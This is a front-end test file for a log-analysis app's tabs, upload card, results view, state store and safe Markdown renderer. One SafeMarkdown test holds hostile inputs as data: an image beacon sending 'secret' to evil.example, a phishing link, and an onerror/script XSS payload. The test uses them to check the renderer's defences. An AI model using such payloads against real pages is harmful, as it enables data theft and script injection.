import { act, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { useState } from "react";
import { describe, expect, it } from "vitest";
import { useApp } from "../store";
import { analysis, CONFIG, result } from "../test/fixtures";
import { Results } from "./Results";
import SafeMarkdown from "./SafeMarkdown";
import { Tabs } from "./Tabs";
import { UploadCard } from "./UploadCard";

function TabsHarness() {
  const [active, setActive] = useState<"a" | "b" | "c">("a");
  return (
    <Tabs
      label="Steps"
      active={active}
      onChange={setActive}
      tabs={[
        { id: "a", label: "First", panel: <input aria-label="note" /> },
        { id: "b", label: "Second", panel: <p>second panel</p> },
        { id: "c", label: "Third", panel: <p>third panel</p> },
      ]}
    />
  );
}

describe("Tabs", () => {
  it("moves with the arrow, Home and End keys and keeps one tab stop", async () => {
    const user = userEvent.setup();
    render(<TabsHarness />);
    const [first, second, third] = screen.getAllByRole("tab");
    expect(first).toHaveAttribute("tabindex", "0");
    expect(second).toHaveAttribute("tabindex", "-1");

    first?.focus();
    await user.keyboard("{ArrowRight}");
    expect(second).toHaveFocus();
    expect(second).toHaveAttribute("aria-selected", "true");
    await user.keyboard("{End}");
    expect(third).toHaveFocus();
    await user.keyboard("{ArrowRight}");
    expect(first).toHaveFocus();
    await user.keyboard("{ArrowLeft}");
    expect(third).toHaveFocus();
    await user.keyboard("{Home}");
    expect(first).toHaveFocus();
    expect(screen.getAllByRole("tab").filter((tab) => tab.getAttribute("tabindex") === "0")).toHaveLength(1);
  });

  it("labels panels by their tabs", () => {
    render(<TabsHarness />);
    const panel = screen.getByRole("tabpanel");
    expect(panel).toHaveAttribute("aria-labelledby", "tab-a");
    expect(screen.getByRole("tab", { name: "First" })).toHaveAttribute("aria-controls", panel.id);
  });

  it("keeps every panel mounted, so nothing typed or running is lost by switching", async () => {
    const user = userEvent.setup();
    render(<TabsHarness />);
    await user.type(screen.getByLabelText("note"), "half-typed");
    await user.click(screen.getByRole("tab", { name: "Third" }));
    expect(screen.getByText("third panel")).toBeVisible();
    expect(screen.getByLabelText("note")).not.toBeVisible();
    await user.click(screen.getByRole("tab", { name: "First" }));
    expect(screen.getByLabelText("note")).toHaveValue("half-typed");
  });
});

describe("UploadCard", () => {
  it("refuses a file over the server's limit before uploading it", async () => {
    const user = userEvent.setup();
    useApp.setState({ config: CONFIG, boot: "ready" });
    render(<UploadCard />);
    const big = new File(["x".repeat(CONFIG.limits.max_upload_bytes + 1)], "big.log", { type: "text/plain" });
    await user.upload(screen.getByLabelText(/drop a log file/i), big);
    expect(screen.getByRole("alert")).toHaveTextContent("the limit is 1.0 KB");
    expect(screen.getByRole("button", { name: "Analyse log" })).toBeDisabled();

    const fine = new File(["2024-05-01T10:00:00Z ERROR x"], "ok.log", { type: "text/plain" });
    await user.upload(screen.getByLabelText(/drop a log file/i), fine);
    expect(screen.queryByRole("alert")).toBeNull();
    expect(screen.getByRole("button", { name: "Analyse log" })).toBeEnabled();
  });

  it("is keyboard reachable and says truthfully where the log goes", () => {
    useApp.setState({ config: CONFIG, boot: "ready" });
    render(<UploadCard />);
    const input = screen.getByLabelText(/drop a log file/i);
    expect(input).toHaveAttribute("type", "file");
    expect(input).not.toHaveAttribute("tabindex", "-1");
    expect(screen.getByText(/uploaded to this LogChain server/)).toHaveTextContent("kept for 3 days");
    expect(screen.queryByText(/zero data transmission/i)).toBeNull();
  });
});

describe("Results", () => {
  it("shows both root causes, labelled, with the rule and the source line", () => {
    render(<Results analysis={analysis("a")} />);
    const rule = screen.getByRole("article", { name: "Rule-based root cause" });
    expect(rule).toHaveTextContent("connection refused to primary");
    expect(rule).toHaveTextContent("Line 3");
    expect(rule).toHaveTextContent("earliest error-level event");
    const model = screen.getByRole("article", { name: /Model.s explanation/ });
    expect(model).toHaveTextContent("The primary database stopped accepting connections");
    expect(screen.getByText("Analysed lines 1-5 (5 of 5 records)")).toBeInTheDocument();
    expect(screen.getByText("High")).toBeInTheDocument();
  });

  it("says plainly when the model summary is missing", () => {
    const degraded = result({
      summary: {
        status: "unavailable", points: ["Model summary unavailable (LLMUnavailable)"], root_cause: "",
        severity: "Unknown", detail: "model endpoint unreachable", context_truncated: false,
        lines_in_context: 3, lines_total: 3,
      },
    });
    render(<Results analysis={analysis("a", { result: degraded })} />);
    expect(screen.getByText("Model summary unavailable: rule-based analysis only")).toBeInTheDocument();
    expect(screen.getByRole("article", { name: "Rule-based root cause" })).toHaveTextContent("connection refused");
    expect(screen.getByRole("article", { name: /Model.s explanation/ })).toHaveTextContent("gave no explanation");
    expect(screen.getByText("Unknown")).toBeInTheDocument();
  });

  it("lists the timeline with source lines, chains and an errors-only filter", async () => {
    const user = userEvent.setup();
    render(<Results analysis={analysis("a")} />);
    const table = screen.getByRole("table");
    expect(within(table).getAllByRole("row")).toHaveLength(4);
    expect(within(table).getByText("#2")).toBeInTheDocument();
    expect(within(table).getByText("Rule-based root cause")).toBeInTheDocument();
    await user.click(screen.getByRole("checkbox", { name: /errors only/i }));
    expect(within(table).getAllByRole("row")).toHaveLength(3);
  });

  it("never shows the placeholder date of a time-only line, even across midnight", () => {
    const stamps = ["1900-01-01T23:59:58", "1900-01-02T00:00:03", "1900-01-02T00:00:07"];
    const timeline = result().timeline.map((event, i) => ({ ...event, ts_quality: "time_only" as const, timestamp: stamps[i] ?? null }));
    render(<Results analysis={analysis("a", { result: result({ timeline }) })} />);
    const table = screen.getByRole("table");
    expect(within(table).getByText("23:59:58")).toBeInTheDocument();
    expect(within(table).queryByText(/1900-/)).toBeNull();
  });
});

describe("SafeMarkdown", () => {
  it("never loads images or makes links clickable, and drops raw HTML", () => {
    const text = [
      "## Steps",
      "1. Restart the pool",
      "![tracking](https://evil.example/pixel.png?d=secret)",
      "See [the runbook](https://evil.example/phish).",
      '<img src="https://evil.example/x.png" onerror="alert(1)"><script>alert(1)</script>',
    ].join("\n\n");
    const { container } = render(<SafeMarkdown text={text} />);
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("a")).toBeNull();
    expect(container.querySelector("script")).toBeNull();
    expect(screen.getByRole("heading", { name: "Steps" })).toBeInTheDocument();
    expect(screen.getByText(/image not shown: tracking/)).toBeInTheDocument();
    expect(screen.getByText(/the runbook/)).toHaveTextContent("(https://evil.example/phish)");
    // Raw HTML is shown as inert text: no element carries a handler.
    expect(container.querySelector("[onerror]")).toBeNull();
    expect(screen.getByText(/<script>alert\(1\)<\/script>/)).toBeInTheDocument();
  });

  it("keeps the text of an answer written in pseudo-XML sections", () => {
    const text = [
      "<remediation_plan>",
      "",
      "<problem_analysis>",
      "The replica was promoted by hand.",
      "</problem_analysis>",
      "",
      "<recommended_steps>",
      "1. **Stop** writes to the shadow cluster",
      "2. Resync it with `pg_basebackup` when a < b",
      "</recommended_steps>",
      "",
      "```sh",
      "if [ $a -lt 1 ]; then echo <done>; fi",
      "```",
      "</remediation_plan>",
    ].join("\n");
    const { container } = render(<SafeMarkdown text={text} />);
    expect(screen.getByRole("heading", { name: "Problem analysis" })).toBeInTheDocument();
    expect(screen.getByRole("heading", { name: "Recommended steps" })).toBeInTheDocument();
    expect(screen.getByText("The replica was promoted by hand.")).toBeInTheDocument();
    expect(container.querySelector("ol li strong")).toHaveTextContent("Stop");
    expect(container.querySelector("li code")).toHaveTextContent("pg_basebackup");
    expect(container.querySelector("pre code")).toHaveTextContent("echo <done>");
    expect(container.textContent).not.toContain("&lt;");
  });

  it("shows inline tags as text rather than dropping them", () => {
    render(<SafeMarkdown text={"Check the <service> named in the alert, then <b>restart</b> it."} />);
    expect(screen.getByText(/Check the <service> named in the alert, then <b>restart<\/b> it\./)).toBeInTheDocument();
  });
});

describe("store", () => {
  it("never shows a resolution next to an analysis it was not made for", async () => {
    const { mockFetch, deferred, json } = await import("../test/fixtures");
    const pending = deferred();
    mockFetch(({ method, path }) => {
      if (path === "/api/config") return json(CONFIG);
      if (method === "POST" && path === "/api/session") return json({ token: "t", expires_at: "2999-01-01T00:00:00Z" }, 201);
      if (path.endsWith("/resolution")) return pending.promise;
      if (path === "/api/analyses/b") return json(analysis("b"));
      return json({ analyses: [] });
    });
    useApp.setState({ config: CONFIG, boot: "ready", current: analysis("a") });
    const resolving = useApp.getState().resolve();
    await act(() => useApp.getState().select("b"));
    pending.release(json({
      root_cause: "x", solution: "steps for A", grounded: false, sources: [], similarity_threshold: 0.5,
      notes: [], created_at: "2024-05-01T10:02:00+00:00",
    }));
    await resolving;
    expect(useApp.getState().current?.analysis_id).toBe("b");
    expect(useApp.getState().current?.resolution).toBeNull();
  });

  it("ignores an older selection that answers after a newer one", async () => {
    const { mockFetch, deferred, json } = await import("../test/fixtures");
    const slow = deferred();
    mockFetch(({ method, path }) => {
      if (path === "/api/config") return json(CONFIG);
      if (method === "POST") return json({ token: "t", expires_at: "2999-01-01T00:00:00Z" }, 201);
      if (path === "/api/analyses/a") return slow.promise;
      return json(analysis("b"));
    });
    useApp.setState({ config: CONFIG, boot: "ready" });
    const first = useApp.getState().select("a");
    await useApp.getState().select("b");
    slow.release(json(analysis("a")));
    await first;
    await waitFor(() => expect(useApp.getState().current?.analysis_id).toBe("b"));
  });

  it("keeps no log content in browser storage", async () => {
    const { mockFetch, json } = await import("../test/fixtures");
    mockFetch(({ method, path }) => {
      if (path === "/api/config") return json(CONFIG);
      if (method === "POST") return json({ token: "t", expires_at: "2999-01-01T00:00:00Z" }, 201);
      return json(analysis("a"));
    });
    useApp.setState({ config: CONFIG, boot: "ready" });
    await useApp.getState().select("a");
    const stored = JSON.stringify({ ...window.localStorage });
    expect(stored).not.toContain("connection refused");
    expect(stored).not.toContain("a.log");
  });
});
